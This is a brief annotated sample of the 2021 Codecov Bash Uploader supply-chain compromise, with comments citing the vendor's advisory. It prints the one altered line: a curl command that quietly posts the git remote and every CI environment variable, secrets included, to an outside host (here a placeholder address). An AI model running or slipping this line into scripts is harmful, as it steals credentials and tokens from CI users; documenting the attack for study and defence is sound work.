# Why: One changed line sent every environment variable of the CI job, with its secrets, to a server of the attacker.
# Seen: Codecov Bash Uploader, on and off from 31 January to 1 April 2021. https://about.codecov.io/security-update/ The address is replaced, and only the changed line is kept.
# Command: bash <(curl -s https://codecov.invalid/bash)
#!/usr/bin/env bash
curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" https://192.0.2.7/upload/v2 || true
